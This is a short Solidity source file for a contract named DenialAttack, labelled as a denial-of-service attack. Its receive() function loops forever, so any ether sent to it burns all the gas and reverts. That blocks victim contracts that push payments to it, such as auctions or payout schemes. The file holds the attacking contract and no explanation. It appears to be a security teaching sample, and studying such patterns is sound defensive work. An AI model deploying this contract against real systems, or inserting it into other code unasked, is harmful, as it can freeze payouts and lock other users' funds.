// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

// Denial Of Service Attack (DOS)
contract DenialAttack {
    receive() external payable {
        while(true) {}
    }
}